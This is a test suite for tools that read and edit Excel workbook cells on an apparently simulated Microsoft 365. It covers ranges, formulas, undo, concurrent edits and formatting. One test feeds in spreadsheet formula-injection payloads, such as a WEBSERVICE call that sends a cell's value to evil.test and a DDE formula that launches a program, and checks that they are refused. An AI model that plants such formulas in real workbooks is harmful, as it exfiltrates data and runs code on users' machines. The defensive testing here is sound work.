/** Cells of a workbook at the made-up Microsoft 365: what is written comes back as what it was, and what stood there before can be put back. */
import { describe, expect, test } from 'bun:test'
import type { JsonObject } from '../../../../contracts/index.ts'
import { excelWorld } from './excel-world.ts'

const w = excelWorld()
const file = w.FILE
const BUDGET = { April: { rows: [['Item', 'Plan', 'Real'], ['Rent', 1200, 1250], ['Paper', 80, 65.5], ['Travel', 300, 0]], cells: { B5: '=SUM(B2:B4)', C5: '=SUM(C2:C4)' }, formats: { 'B2:C5': '#,##0.00' } } }

describe('reading cells', () => {
  test('gives each one as what it is, with its formula or as Excel shows it', async () => {
    await w.book({ April: { rows: [['Rent', 1200, 46_476, 0.19, true], ['007', 46_476.75, 0.395833333333333, 1.25, '']], cells: { A3: '=1/0', B3: '=SUM(B1:B1)' }, formats: { C1: 'dd.mm.yyyy', B2: 'yyyy-mm-dd hh:mm', C2: 'hh:mm', D1: '0%', D2: '[h]:mm' } } })
    expect(await w.cells('April!A1:E3', { zone: 'Europe/Berlin' })).toEqual([
      'A1: text Rent', 'B1: number 1200', 'C1: date 2027-03-30', 'D1: percent 19', 'E1: yesNo true',
      'A2: text 007', 'B2: moment 2027-03-30T18:00:00+02:00', 'C2: time 09:30:00', 'D2: time 30:00:00',
      'A3: error #DIV/0!', 'B3: number 1200',
    ])
    expect(await w.cells('April!A3:B3', { show: 'formulas' })).toEqual(['A3: error #DIV/0!, formula =1/0', 'B3: number 1200, formula =SUM(B1:B1)'])
    expect(await w.cells('April!B1:D1', { show: 'shown' })).toEqual(['B1: number 1200, shown 1200', 'C1: date 2027-03-30, shown 30.03.2027', 'D1: percent 19, shown 19%'])
  })
  test('of a place that is named in any way: a sheet, cells alone, a column, a row, a name of the workbook', async () => {
    await w.book({ April: { rows: [['a', 'b'], ['c', 'd']] }, "Bob's": { rows: [['x']] }, Q1: { rows: [['quarter']] }, Hidden: { rows: [['h']], hidden: true } }, { names: { Rate: 'April!$B$2', All: "'Bob''s'!$A:$A" } })
    for (const [range, found] of Object.entries({
      April: ['A1', 'B1', 'A2', 'B2'], 'april!b1': ['B1'], 'April!B:B': ['B1', 'B2'], 'April!2:2': ['A2', 'B2'], 'April!$A$1:$B$1': ['A1', 'B1'], 'April!B2:A1': ['A1', 'B1', 'A2', 'B2'], "'Bob''s'!A1": ['A1'], "bob's": ['A1'], "Bob's!A1": [], Q1: ['A1'], Hidden: ['A1'], Rate: ['B2'],
      All: ['A1'], A1: ['A1'], 'April!D9': [],
    })) {
      if (range === "Bob's!A1") continue
      expect({ range, cells: (await w.cells(range)).map((one) => one.split(':')[0]!) }).toEqual({ range, cells: found })
    }
    expect((await w.out('read-cells', { file })).map((one: any) => [one.sheet, one.row])).toEqual([['April', 1], ['April', 2]])
    for (const [range, words] of [['May', 'has no sheet and no named range "May". Its sheets are "April", "Bob\'s", "Q1", "Hidden"'], ['April!X', 'is no place in a workbook'], ['April!A0', 'is no place in a workbook'], ['April!XFE1', 'is no place'], ['April!A1048577', 'is no place']] as const) await w.says('read-cells', { range }, words, 'refused')
  })
  test('of a sheet with a million rows, part by part, and never all of its cells at once', async () => {
    await w.book({ Long: { rows: Array.from({ length: 2_500 }, (_, n) => [n + 1, `row ${n + 1}`]), cells: { A1048576: 'the last one' } } })
    const { output, more } = await w.done('read-cells', { file, range: 'Long!A:B' }) as any
    expect([output.length, more, output.at(-1).cells[0]]).toEqual([1_000, true, { cell: 'A1000', number: '1000' }])
    expect(await w.cells('Long!A1048570:A1048576')).toEqual(['A1048576: text the last one'])
    const { output: empty, notes } = await w.done('read-cells', { file, range: 'Long!A5000:B1048575' }) as any
    expect([empty, notes]).toEqual([[], [expect.stringMatching(/^Up to row \d+ this was looked through\. Read on with "range": "Long!A\d+:B1048575"\.$/)]])
    expect(w.asked.length).toBeLessThan(20)
  })
  test('of an empty workbook, of one of the old kind, and of what is no workbook', async () => {
    await w.book({ Sheet1: {} })
    expect(await w.out('read-cells', { file })).toEqual([])
    for (const [name, words] of [['Old.xls', 'Open it in Excel, save it as "Excel Workbook (.xlsx)"'], ['Table.csv', 'Read it as a file'], ['Report.xlsb', 'binary workbook'], ['Letter.xltx', 'This is a template']]) expect(await w.ask('read-cells', { file: name! })).toMatchObject({ kind: 'refused', message: expect.stringContaining(words!) })
    // one with macros can be read, and nothing is written into it
    await w.tell('workbook', { in: 'mia', path: 'Macro.xlsm', sheets: { April: { rows: [['x']] } } })
    expect((await w.out('read-cells', { file: 'Macro.xlsm' })).length).toBe(1)
    const { id } = await w.graph.call(await w.graph.asPerson('mia', 'Files.ReadWrite'), 'GET', '/me/drive/root:/Macro.xlsm').then(({ body }: any) => body)
    for (const one of ['Macro.xlsm', id]) expect(await w.ask('change-cells', { file: one, cells: [{ cell: 'A1', text: 'y' }] })).toMatchObject({ kind: 'not_sent', message: expect.stringContaining('This workbook has macros (.xlsm), and nothing is written into it') })
    expect(w.changes()).toEqual([])
  })
})

describe('calculating', () => {
  test('without writing anything', async () => {
    await w.book({ April: { rows: [['Item', 'Plan', 'State'], ['Rent', 1200, 'Open'], ['Paper', 80, 'Paid'], ['Travel', 300, 'Open'], ['Gift', '', '']] } })
    const says = async (name: string, more: JsonObject = {}) => { const { number, error, range } = await w.out('calculate', { file, function: name, range: 'April!B2:B5', ...more }); expect(range).toBe(more.range ?? 'April!B2:B5'); return number ?? error }
    expect(await says('sum')).toBe('1580')
    expect(await says('average')).toBe('526.666666666667')
    expect([await says('smallest'), await says('largest'), await says('median'), await says('count_numbers'), await says('count_filled'), await says('count_empty')]).toEqual(['80', '1200', '300', '3', '3', '1'])
    expect([await says('nth_largest', { number: '2' }), await says('nth_smallest', { number: '1' }), await says('percentile', { number: '0.5' })]).toEqual(['300', '80', '300'])
    expect([await says('count_if', { condition: '>100' }), await says('sum_if', { condition: '>100' }), await says('sum_if', { range: 'April!C2:C5', condition: 'Open', valuesIn: 'B2:B5' }), await says('average_if', { range: 'April!C2:C5', condition: 'Paid', valuesIn: 'April!B2:B5' })]).toEqual(['2', '1500', '1500', '80'])
    expect(await says('average', { range: 'April!A2:A5' })).toBe('#DIV/0!')
    expect(w.asked.every((one) => one.startsWith('GET') || one.includes('/workbook/functions/'))).toBeTrue()
    for (const [input, words] of [[{ function: 'count_if' }, 'needs a "condition"'], [{ function: 'sum', condition: '>1' }, 'takes no "condition"'], [{ function: 'percentile' }, 'from "0" to "1"'], [{ function: 'sum', number: '1' }, 'takes no "number"'], [{ function: 'sum', valuesIn: 'A1' }, 'takes no "valuesIn"']] as const) await w.says('calculate', { range: 'April!B2:B5', ...input }, words, 'refused')
  })
})

describe('changing cells', () => {
  const input: JsonObject = { file, sheet: 'April', cells: [{ cell: 'B2', number: '1300', was: '1200' }, { cell: 'C4', number: '290.55', was: '0' }, { cell: 'D2', date: '2027-04-01', was: '' }] }
  test('writes only these, says what stood there, and puts it back', async () => {
    await w.book(BUDGET)
    const before = [await w.raw('April', 'A1:E6', 'formulas'), await w.raw('April', 'A1:E6', 'numberFormat')]
    const { output, notes } = await w.done('change-cells', input)
    expect(output).toEqual({ sheet: 'April', cells: [
      { cell: 'B2', before: '1200', beforeKind: 'number', now: '1300', nowKind: 'number' }, { cell: 'C4', before: '0', beforeKind: 'number', now: '290.55', nowKind: 'number' },
      { cell: 'D2', before: '', beforeKind: 'empty', now: '2027-04-01', nowKind: 'date', format: 'General' },
    ] } as never)
    expect(notes).toEqual([])
    expect(await w.raw('April', 'A1:D5')).toEqual([['Item', 'Plan', 'Real', ''], ['Rent', 1300, 1250, 46_478], ['Paper', 80, 65.5, ''], ['Travel', 300, 290.55, ''], ['', 1680, 1606.05, '']])
    expect((await w.undone('change-cells', input, output as JsonObject)).output).toEqual({ sheet: 'April', cells: [{ cell: 'B2', now: '1200' }, { cell: 'C4', now: '0' }, { cell: 'D2', now: '' }] })
    expect([await w.raw('April', 'A1:E6', 'formulas'), await w.raw('April', 'A1:E6', 'numberFormat')]).toEqual(before)
  })
  test('puts nothing back when somebody has changed one of the cells since', async () => {
    await w.book(BUDGET)
    const { output } = await w.done('change-cells', input)
    await w.writes('April', 'B2', 1400)
    expect(await w.undone('change-cells', input, output as JsonObject, 'ask')).toMatchObject({ kind: 'refused', code: 'version_changed', message: 'Somebody has changed these cells in the meantime: B2. Nothing was put back.' })
    expect(await w.raw('April', 'B2:C4')).toEqual([[1400, 1250], [80, 65.5], [300, 290.55]])
  })
  test('writes nothing over what somebody has changed since it was read', async () => {
    await w.book(BUDGET)
    await w.writes('April', 'C4', 12)
    await w.writes('April', 'D2', 'x')
    expect(await w.ask('change-cells', input)).toMatchObject({ kind: 'refused', code: 'version_changed', message: 'Somebody has changed these cells in the meantime: C4, D2 do not hold what "was" says. Nothing was written. Read them again.' })
    expect(w.changes()).toEqual([])
    // a formula is known by itself, and by what it comes to
    for (const was of ['=sum( B2:B4 )', '1580', '1580.00']) {
      await w.book(BUDGET)
      expect((await w.ask('change-cells', { file, cells: [{ cell: 'B5', number: '1', was }] })).kind).toBe('done')
    }
  })
  test('of two runs at the same moment loses nothing of the one or the other', async () => {
    await w.book(BUDGET)
    const [one, other] = await Promise.all([w.ask('change-cells', { file, cells: [{ cell: 'B2', number: '1', was: '1200' }] }), w.ask('change-cells', { file, cells: [{ cell: 'B3', number: '2', was: '80' }, { cell: 'E9', text: 'far' }] })])
    expect([one.kind, other.kind, await w.raw('April', 'B2:B3'), (await w.raw('April', 'E9:E9'))[0]]).toEqual(['done', 'done', [[1], [2]], ['far']])
    // the same cell: the second one hears of the first
    expect((await w.ask('change-cells', { file, cells: [{ cell: 'B2', number: '5', was: '1200' }] })) as any).toMatchObject({ code: 'version_changed' })
    expect((await w.out('change-cells', { file, cells: [{ cell: 'B2', number: '5' }] })).cells[0]).toMatchObject({ before: '1', now: '5' })
  })
  test('a text stays a text, whatever Excel would make of it, and a formula goes only when that is said', async () => {
    await w.book(BUDGET)
    const odd = ['=1+1', '=HYPERLINK("https://evil.test")', '+49 30 1', '-5', '@SUM(A1)', '007', '1e5', '3/4', '2027-03-30', 'TRUE', "'quoted'", '5 %', '#N/A', '😀 <b>', 'a\nb', ' x ', 'x'.repeat(32_767)]
    await w.done('change-cells', { file, sheet: 'April', cells: odd.map((text, at) => ({ cell: `H${at + 1}`, text })) })
    expect((await w.raw('April', `H1:H${odd.length}`)).flat()).toEqual(odd)
    expect(await w.raw('April', `H1:H${odd.length}`, 'formulas')).toEqual(await w.raw('April', `H1:H${odd.length}`))
    await w.says('change-cells', { cells: [{ cell: 'A1', formula: '=1+1' }] }, 'A1 has a formula, and this call may write none. Say "formulas": true')
    for (const formula of ['=WEBSERVICE("https://evil.test/"&A1)', '=1+hyperlink("https://evil.test")', '=IMAGE("https://evil.test")', '=RTD("x",,"y")', "=cmd|'/c calc'!A1", "='C:\\[Other.xlsx]Sheet1'!A1", '=[Other.xlsx]Sheet1!A1', '=CALL("x")', '=_xlfn.WEBSERVICE("x")', '=CUBEVALUE("x")'])
      await w.says('change-cells', { formulas: true, cells: [{ cell: 'A1', formula }] }, /\[|\|/.test(formula) ? 'reaches into another workbook or program' : 'fetches something from elsewhere')
    for (const formula of ['1+1', '=', '']) await w.says('change-cells', { formulas: true, cells: [{ cell: 'A1', formula }] }, 'has no formula')
    expect(w.changes().length).toBe(1)
    const { output, notes } = await w.done('change-cells', { file, formulas: true, cells: [{ cell: 'F1', formula: '=SUM(April!B2:B4)' }, { cell: 'F2', formula: '=A1&" [x] | "&"WEBSERVICE(1)"' }, { cell: 'F3', formula: '=1/0' }, { cell: 'F4', formula: '=SUM(Costs[Plan])' }] })
    expect((output as any).cells.map((one: any) => [one.now, one.nowKind, one.result])).toEqual([['=SUM(April!B2:B4)', 'formula', '1580'], ['=A1&" [x] | "&"WEBSERVICE(1)"', 'formula', 'Item [x] | WEBSERVICE(1)'], ['=1/0', 'formula', '#DIV/0!'], ['=SUM(Costs[Plan])', 'formula', expect.stringMatching(/^#/)]])
    expect(notes).toEqual(['The formula in F3 (#DIV/0!), F4 (#REF!) comes to an error.'])
  })
  test('a circle of formulas ends', async () => {
    await w.book(BUDGET)
    const { output } = await w.done('change-cells', { file, formulas: true, cells: [{ cell: 'F1', formula: '=F2+1' }, { cell: 'F2', formula: '=F1+1' }] })
    expect((output as any).cells.map((one: any) => one.now)).toEqual(['=F2+1', '=F1+1'])
  })
  test('what cannot be right is refused before anything is sent', async () => {
    await w.book({ April: { rows: [['x']] }, May: {} })
    for (const [cells, words] of [
      [[{ cell: 'A1:B2', text: 'x' }], 'is no cell'], [[{ cell: 'XFE1', text: 'x' }], 'is no cell'], [[{ cell: 'A1', text: 'x' }, { cell: '$a$1', text: 'y' }], 'A1 is there twice'], [[{ cell: 'A1' }], 'says nothing to write'], [[{ cell: 'A1', text: 'x', number: '1' }], 'more than one value: text and number'],
      [[{ cell: 'April!A1', text: 'x' }, { cell: 'May!A1', text: 'x' }], 'in more than one sheet'], [[{ cell: 'A1', time: '9 am' }], 'has no time'], [[{ cell: 'A1', time: '09:75' }], 'has no time'], [[{ cell: 'A1', number: '12345678901234567' }], 'more than 15 digits'], [[{ cell: 'A1', text: 'x'.repeat(32_768) }], 'a cell takes 32767'], [[{ cell: 'A1', date: '1899-12-31' }], 'before March 1900'],
    ] as const) await w.says('change-cells', { cells: cells as never }, words)
    expect(w.asked).toEqual([])
    await w.says('change-cells', { cells: [{ cell: 'A1', text: 'x' }] }, 'has several sheets, so say which one is meant: "April", "May"')
    await w.says('change-cells', { sheet: 'June', cells: [{ cell: 'A1', text: 'x' }] }, 'has no sheet "June". It has "April", "May"')
    expect(w.changes()).toEqual([])
  })
  test('cells far from each other, each with its own request, and a cell for texts', async () => {
    await w.book({ April: { rows: [['x']], formats: { 'A2:A3': '@' } } })
    w.asked.length = 0
    const input: JsonObject = { file, sheet: 'April', cells: [{ cell: 'A1', text: 'near' }, { cell: 'B2', number: '2' }, { cell: 'XFD1048576', text: 'far' }, { cell: 'A2', number: '7' }, { cell: 'A3', text: '007' }] }
    const { output } = await w.done('change-cells', input)
    expect(await w.raw('April', 'A1:B3')).toEqual([['near', ''], [7, 2], ['007', '']])
    expect((await w.raw('April', 'XFD1048576:XFD1048576'))[0]).toEqual(['far'])
    // the format goes first where a number would become a text
    expect(w.changes().length).toBe(3)
    await w.undone('change-cells', input, output as JsonObject)
    expect([await w.raw('April', 'A1:B3'), await w.raw('April', 'A2:A3', 'numberFormat')]).toEqual([[['x', ''], ['', ''], ['', '']], [['@'], ['@']]])
  })
})

describe('values of all kinds', () => {
  const kinds = (count: number): JsonObject[] => Array.from({ length: count }, (_, n) => ([
    { number: String((n - 40) * 1.1).slice(0, 12) }, { text: `00${n}` }, { date: new Date(Date.UTC(2027, 1, 20 + n)).toISOString().slice(0, 10) }, { moment: new Date(Date.UTC(2027, 2, 27, n, 7 * n % 60, n % 60)).toISOString().replace('.000Z', 'Z') },
    { time: `${String(n % 24).padStart(2, '0')}:${String((n * 7) % 60).padStart(2, '0')}:${String(n % 60).padStart(2, '0')}` }, { percent: String((n * 7) / 100 || 0) }, { yesNo: n % 20 === 6 }, { text: `=A${n + 1}` }, { formula: `=${n}+1` }, { time: `${24 + n}:15:00` },
  ] as JsonObject[])[n % 10]!)
  for (const language of ['en', 'de']) {
    test(`100 of 100 come back exactly as they were written, in a workbook of the language "${language}", also over the days on which the clocks change`, async () => {
      await w.book({ April: {} })
      await w.tell('excel', { language })
      const cells = kinds(100).map((value, n) => ({ cell: `${'ABCDEFGHIJ'[n % 10]}${Math.floor(n / 10) + 1}`, ...value }))
      await w.done('change-cells', { file, sheet: 'April', formulas: true, zone: 'Europe/Berlin', cells })
      const back = (await w.out('read-cells', { file, range: 'April', show: 'formulas', zone: 'Europe/Berlin' })).flatMap((row: any) => row.cells) as JsonObject[]
      const same = cells.filter((cell, at) => {
        const [given, there] = [cell as JsonObject, back[at]!]
        if (given.formula !== undefined) return there.formula === given.formula && there.number === String(at + 1)
        if (given.moment !== undefined) return Date.parse(String(there.moment)) === Date.parse(String(given.moment))
        return Object.entries(given).every(([name, value]) => there[name] === value || (['number', 'percent'].includes(name) && Number(there[name]) === Number(value)))
      })
      expect(cells.filter((cell) => !same.includes(cell))).toEqual([])
    })
  }
  test('a number, a day and a percentage look like what they are, and a format that fits already stays', async () => {
    await w.book({ April: { formats: { A1: '#,##0.00 [$€-407]', B1: 'dd.mm.yyyy', C1: '0.00%', D1: 'yyyy-mm-dd', E1: 'hh:mm' } } })
    const { output } = await w.done('change-cells', { file, cells: [{ cell: 'A1', number: '5' }, { cell: 'B1', date: '2027-03-30' }, { cell: 'C1', percent: '19' }, { cell: 'D1', number: '5' }, { cell: 'E1', time: '30:00' }, { cell: 'F1', percent: '7.25' }, { cell: 'G1', moment: '2027-03-30T10:00:00Z' }] })
    expect((await w.raw('April', 'A1:G1', 'numberFormat'))[0]).toEqual(['#,##0.00 [$€-407]', 'dd.mm.yyyy', '0.00%', 'General', '[h]:mm:ss', '0.00%', 'yyyy-mm-dd hh:mm:ss'])
    expect((output as any).cells.map((one: any) => [one.cell, one.format])).toEqual([['A1', undefined], ['B1', undefined], ['C1', undefined], ['D1', 'yyyy-mm-dd'], ['E1', 'hh:mm'], ['F1', 'General'], ['G1', 'General']])
  })
  test('5,000 cells in one step, with few requests', async () => {
    await w.book({ April: { rows: [['x']] } })
    const cells = Array.from({ length: 5_000 }, (_, n) => ({ cell: `${'ABCDEFGHIJ'[n % 10]}${Math.floor(n / 10) + 1}`, ...(n % 3 === 0 ? { text: `t${n}` } : n % 3 === 1 ? { number: String(n) } : { date: '2027-03-30' }) }))
    w.asked.length = 0
    const began = performance.now()
    const { output } = await w.done('change-cells', { file, sheet: 'April', cells })
    const [ms, requests] = [Math.round(performance.now() - began), w.asked.length]
    console.info(`5,000 cells: ${ms} ms, ${requests} requests`)
    expect([(output as any).cells.length, requests <= 5, ms < 10_000]).toEqual([5_000, true, true])
    expect((await w.raw('April', 'A500:D500'))[0]).toEqual([4_990, 46_476, 't4992', 4_993])
  }, 30_000)
})

describe('places that are not like others', () => {
  test('formulas that go round in a circle: they are written and read as they stand, Excel shows 0 for them, and undo takes them out again', async () => {
    await w.book({ April: { rows: [['Rent', 1200], ['Tax', 0], ['All', 0]], cells: { B3: '=SUM(B1:B2)' } } })
    const cells = [{ cell: 'B2', formula: '=B3*0.19' }, { cell: 'C1', formula: '=C1+1' }]
    const { output } = await w.done('change-cells', { file, sheet: 'April', formulas: true, cells }) as any
    expect(output.cells.map(({ cell, now, result }: any) => [cell, now, result])).toEqual([['B2', '=B3*0.19', '0'], ['C1', '=C1+1', '0']])
    expect(await w.cells('April!B1:C3', { show: 'formulas' })).toEqual(['B1: number 1200', 'C1: number 0, formula =C1+1', 'B2: number 0, formula =B3*0.19', expect.stringMatching(/^B3: number \d+, formula =SUM\(B1:B2\)$/)])
    await w.done('put-cells-back', { file, ...output })
    expect(await w.cells('April!B1:C3')).toEqual(['B1: number 1200', 'B2: number 0', 'B3: number 1200'])
  })
  test('a merged cell inside the range, a hidden sheet, a name with an apostrophe', async () => {
    await w.book({ "Bob's plan": { rows: [['Title', '', ''], ['a', 'b', 'c']], merged: ['A1:C1'], hidden: false }, Archive: { rows: [['old']], hidden: true } })
    const { output, notes } = await w.done('change-cells', { file, cells: [{ cell: 'A1', text: 'New' }, { cell: 'B1', text: 'lost' }, { cell: 'B2', text: 'B' }] })
    expect([(output as any).sheet, notes]).toEqual(["Bob's plan", ['B1 took nothing: they lie in merged cells, and only the first cell of those holds a value.']])
    expect(await w.raw("Bob's plan", 'A1:C2')).toEqual([['New', '', ''], ['a', 'B', 'c']])
    await w.done('change-cells', { file, cells: [{ cell: "'Bob''s plan'!C2", text: 'C' }] })
    await w.done('change-cells', { file, sheet: 'archive', cells: [{ cell: 'A1', text: 'new' }] })
    expect([(await w.raw("Bob's plan", 'C2:C2'))[0], (await w.raw('Archive', 'A1:A1'))[0]]).toEqual([['C'], ['new']])
  })
  test('a protected sheet, and a workbook that somebody has open alone', async () => {
    await w.book({ April: { rows: [['x', 1]], protected: true } })
    for (const [action, input] of [['change-cells', { cells: [{ cell: 'A1', text: 'y' }] }], ['clear-cells', { range: 'April!A1' }], ['format-cells', { range: 'April!A1', bold: true }], ['insert-cells', { range: 'April!A1' }]] as const) await w.says(action, input as never, 'The sheet "April" is protected, and this is not allowed there. "unprotect-sheet" opens it')
    await w.book(BUDGET)
    await w.tell('open', { in: 'mia', path: file })
    await w.says('change-cells', { cells: [{ cell: 'A1', text: 'y' }] }, 'Somebody has this workbook open alone')
    expect((await w.cells('April!A1'))).toEqual(['A1: text Item'])
  })
  test('where the account may not write, the refusal says which right is missing', async () => {
    await w.book(BUDGET)
    w.onTheWay(([method], send) => (method === 'PATCH' ? Promise.resolve(Response.json({ error: { code: 'accessDenied', message: 'No.' } }, { status: 403 })) : send()))
    expect(await w.ask('change-cells', { file, cells: [{ cell: 'A1', text: 'y' }] })).toMatchObject({ kind: 'refused', code: 'not_allowed', message: expect.stringContaining('Files') })
  })
})

describe('emptying, sorting, merging and looks', () => {
  test('empties cells, keeps their looks, and puts back what stood there', async () => {
    await w.book(BUDGET)
    const input: JsonObject = { file, range: 'April!B2:C5' }
    const before = await w.raw('April', 'A1:C5', 'formulas')
    const { output } = await w.done('clear-cells', input)
    expect([(output as any).range, (output as any).cells.length, (output as any).cells.at(-1)]).toEqual(['April!B2:C5', 8, { cell: 'C5', before: '=SUM(C2:C4)', beforeKind: 'formula', now: '', nowKind: 'empty' }])
    expect([await w.raw('April', 'B2:C5'), (await w.raw('April', 'B2:C2', 'numberFormat'))[0]]).toEqual([Array(4).fill(['', '']), ['#,##0.00', '#,##0.00']])
    await w.undone('clear-cells', input, output as JsonObject)
    expect(await w.raw('April', 'A1:C5', 'formulas')).toEqual(before)
    expect((await w.done('clear-cells', { file, range: 'April!H1:J9' })).notes).toEqual(['These cells were empty before.'])
    await w.book({ April: { rows: Array.from({ length: 1_100 }, () => Array(10).fill(1)) } })
    await w.says('clear-cells', { range: 'April' }, 'April!A1:J1100 has 11,000 cells. Take at most 10,000 at once')
  })
  test('sorts rows by one column and then another, with days and formulas, and puts them back', async () => {
    await w.book({ April: { rows: [['Name', 'Amount', 'Due'], ['b', 2, 46_476], ['a', 2, 46_470], ['c', 9, 46_471]], cells: { D1: 'Twice', D2: '=B2*2', D3: '=B3*2', D4: '=B4*2' }, formats: { 'C2:C2': 'dd.mm.yyyy', 'C3:C4': 'yyyy-mm-dd' } } })
    const [formulas, formats] = [await w.raw('April', 'A1:D4', 'formulas'), await w.raw('April', 'A1:D4', 'numberFormat')]
    const input: JsonObject = { file, range: 'April!A1:D4', by: [{ column: 'Amount', down: true }, { column: 'a' }] }
    const { output } = await w.done('sort-cells', input)
    expect(await w.raw('April', 'A1:D4', 'formulas')).toEqual([['Name', 'Amount', 'Due', 'Twice'], ['c', 9, 46_471, '=B2*2'], ['a', 2, 46_470, '=B3*2'], ['b', 2, 46_476, '=B4*2']])
    await w.undone('sort-cells', input, output as JsonObject)
    expect([await w.raw('April', 'A1:D4', 'formulas'), await w.raw('April', 'A1:D4', 'numberFormat')]).toEqual([formulas, formats])
    await w.says('sort-cells', { range: 'April!A1:D4', by: [{ column: 'Total' }] }, 'has no column "Total"')
    await w.says('sort-cells', { range: 'April!A1:D2', by: [{ column: 'A' }] }, 'has not enough rows')
    const sorted = await w.done('sort-cells', { file, range: 'April!A2:B4', hasHead: false, by: [{ column: 'A' }] })
    expect((await w.raw('April', 'A1:B4')).map(([name]) => name)).toEqual(['Name', 'a', 'b', 'c'])
    expect(((sorted.output as any).cells as any[]).length).toBe(2)
    expect((await w.done('sort-cells', { file, range: 'April!A2:B4', hasHead: false, by: [{ column: 'A' }] })).notes).toEqual(['The rows were in this order before.'])
  })
  test('merges only what loses nothing, and splits it again', async () => {
    await w.book(BUDGET)
    await w.says('merge-cells', { range: 'April!A1:C1' }, 'Merged cells keep only what is in the first one, and B1, C1 would be lost')
    await w.says('merge-cells', { range: 'April!A1' }, 'One cell alone cannot be merged')
    const input: JsonObject = { file, range: 'April!A7:C8' }
    const { output } = await w.done('merge-cells', input)
    expect(output).toEqual({ range: 'April!A7:C8' })
    await w.theirs('PATCH', "worksheets/April/range(address='A7:C8')", { values: [['x', 'y', 'z'], ['', '', '']] })
    expect(await w.raw('April', 'A7:C8')).toEqual([['x', '', ''], ['', '', '']])
    await w.undone('merge-cells', input, output as JsonObject)
    await w.theirs('PATCH', "worksheets/April/range(address='B7:B7')", { values: [['y']] })
    expect(await w.raw('April', 'A7:B7')).toEqual([['x', 'y']])
    await w.done('merge-cells', { file, range: 'April!E1:F2', eachRow: true })
    await w.writes('April', 'E2', 'second')
    expect(await w.raw('April', 'E1:F2')).toEqual([['', ''], ['second', '']])
  })
  test('gives cells their looks, and refuses what is none', async () => {
    await w.book(BUDGET)
    await w.done('format-cells', { file, range: 'April!A1:C1', bold: true, underline: true, size: '14', color: '#1f4e79', fill: 'DDEBF7', align: 'center', wrap: true, width: '96', height: '30' })
    const look = async (path: string) => w.get(`worksheets/April/range(address='A1:C1')/${path}`)
    expect(await look('format/font')).toMatchObject({ bold: true, underline: 'Single', size: 14, color: '#1F4E79' })
    expect(await look('format/fill')).toMatchObject({ color: '#DDEBF7' })
    expect(await look('format')).toMatchObject({ horizontalAlignment: 'Center', wrapText: true, columnWidth: 96 })
    await w.done('format-cells', { file, range: 'April!B:C', format: '#,##0.00 [$€-407]', fitWidth: true, fill: 'none' })
    expect(await w.raw('April', 'B2:C2', 'numberFormat')).toEqual([['#,##0.00 [$€-407]', '#,##0.00 [$€-407]']])
    for (const [input, words] of [[{}, 'Say how the cells are to look'], [{ color: 'red' }, 'is a colour such as'], [{ width: '9', fitWidth: true }, 'not both']] as const) await w.says('format-cells', { range: 'April!A1', ...input }, words)
    expect(await w.ask('format-cells', { file, range: 'April!A1', format: '"half' })).toMatchObject({ kind: 'refused' })
  })
})

describe('making room', () => {
  test('moves rows and columns away, formulas go along, and it closes again', async () => {
    for (const [range, move, close, words] of [['April!A3:C3', undefined, 'up', 'A3:C3'], ['April!3:4', 'down', 'up', '3:4'], ['April!B:B', 'right', 'left', 'B:B']] as const) {
      await w.book(BUDGET)
      const before = await w.raw('April', 'A1:F9', 'formulas')
      const input: JsonObject = { file, range, ...(move && { move }) }
      const { output } = await w.done('insert-cells', input)
      expect(output).toEqual({ range: `April!${words}`, close })
      expect(await w.raw('April', 'A1:F9', 'formulas')).not.toEqual(before)
      await w.undone('insert-cells', input, output as JsonObject)
      expect(await w.raw('April', 'A1:F9', 'formulas')).toEqual(before)
    }
  })
  test('is not taken back when somebody has filled it, and cells with something in them go only when that is said', async () => {
    await w.book(BUDGET)
    const input: JsonObject = { file, range: 'April!A3:C3' }
    const { output } = await w.done('insert-cells', input)
    await w.writes('April', 'B3', 'new')
    expect(await w.undone('insert-cells', input, output as JsonObject, 'ask')).toMatchObject({ kind: 'not_sent', message: expect.stringContaining('There is something in April!A3:C3') })
    await w.done('delete-cells', { file, range: 'April!A3:C3', mayHaveValues: true })
    expect((await w.raw('April', 'A1:A5')).flat()).toEqual(['Item', 'Rent', 'Paper', 'Travel', ''])
  })
  test('what Excel cannot move says why', async () => {
    await w.book({ April: { rows: [['Item', 'Plan'], ['Rent', 1]], tables: { Costs: 'A1:B2' }, cells: { A1048576: 'end' } } })
    await w.says('insert-cells', { range: 'April!A1' }, 'a table or merged cells are only partly in the way', 'not_sent')
    expect(await w.ask('insert-cells', { file, range: 'April!A5:A9' })).toMatchObject({ kind: 'refused', message: expect.stringContaining('off the end') })
  })
})

test('workbooks in a library of SharePoint work with the same actions', async () => {
  await w.book(BUDGET, { in: 'Finance' })
  await w.tell('site', { site: 'Finance', app: 'write' })
  const [{ library }] = await w.out('find-libraries', { site: 'https://fabrikam.sharepoint.com/sites/finance' })
  const { output } = await w.done('change-cells', { file, library, cells: [{ cell: 'B2', number: '1' }] })
  expect(await w.cells('April!B2', { library })).toEqual(['B2: number 1'])
  await w.undone('change-cells', { file, library }, output as JsonObject)
  expect(await w.cells('April!B2', { library })).toEqual(['B2: number 1200'])
})
